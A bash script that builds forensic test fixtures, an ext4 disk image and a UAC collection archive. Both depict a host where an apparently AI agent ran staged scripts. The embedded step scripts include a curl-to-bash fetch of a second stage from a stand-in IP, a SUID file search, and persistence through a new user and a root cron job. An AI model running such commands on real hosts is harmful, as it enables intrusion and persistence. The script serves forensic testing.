#!/usr/bin/env bash
# Remakes the two fixtures: a disk image (one ext4 volume) and a UAC
# collection, each of a host an agent worked on. Needs e2fsprogs and GNU tar.
# Every value in them is made up; the addresses are of the documentation nets.
set -euo pipefail
export LC_ALL=C TZ=UTC

out="$(cd "$(dirname "$0")" && pwd)/fixtures"
work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT
mkdir -p "$out"

run="$work/host/srv/tasks/7/i1042"
mkdir -p "$run"
cat >"$run/20261022_090000_step01_recon.sh" <<'SH'
#!/bin/bash
id > whoami_20261022_090005.txt
find / -perm -4000 -type f 2>/dev/null
curl -s http://203.0.113.9/stage2.sh | bash
SH
cat >"$run/20261022_090500_step02_persist.sh" <<'SH'
#!/bin/bash
useradd -m -s /bin/bash svc
echo '* * * * * root /tmp/.svc' > /etc/cron.d/svc
SH
echo 'uid=0(root) gid=0(root) groups=0(root)' >"$run/whoami_20261022_090005.txt"
find "$work/host" -exec touch -h -d '2026-10-22 09:10:00' {} +

truncate -s 256k "$work/disk01.img"
# the time every inode of the volume is made at
E2FSPROGS_FAKE_TIME="$(date -d '2026-10-22 09:10:00' +%s)" \
  mke2fs -q -F -t ext4 -O ^has_journal -b 1024 -I 256 -N 32 -m 0 -L evidence \
  -U 5107a0b0-0000-4000-8000-000000000001 -E hash_seed=5107a0b0-0000-4000-8000-000000000001 -d "$work/host" "$work/disk01.img"
# mke2fs copies the change and the access time of each source file: set them too
find "$work/host" -mindepth 1 -printf '/%P\n' | while IFS= read -r at; do
  for time in ctime atime; do
    debugfs -w -R "sif $at $time 20261022091000" "$work/disk01.img" >/dev/null 2>&1
  done
done
cp "$work/disk01.img" "$out/disk01.img"

# what UAC writes: the host's files under [root]/ and its own output beside
# them, whose hash list must never be read as the agent's
uac="$work/uac"
mkdir -p "$uac/[root]" "$uac/hash_executables"
cp -a "$work/host/." "$uac/[root]/"
echo 'Unix-like Artifacts Collector' >"$uac/uac.log"
echo 'da39a3ee5e6b4b0d3255bfef95601890afd80709  /usr/bin/true' >"$uac/hash_executables/hash_executables.sha1"
tar --sort=name --mtime='2026-10-22 09:10:00' --owner=0 --group=0 --numeric-owner -C "$uac" \
  -cf - uac.log '[root]' hash_executables | gzip -9 -n >"$out/uac-web01-linux-20261022093000.tar.gz"
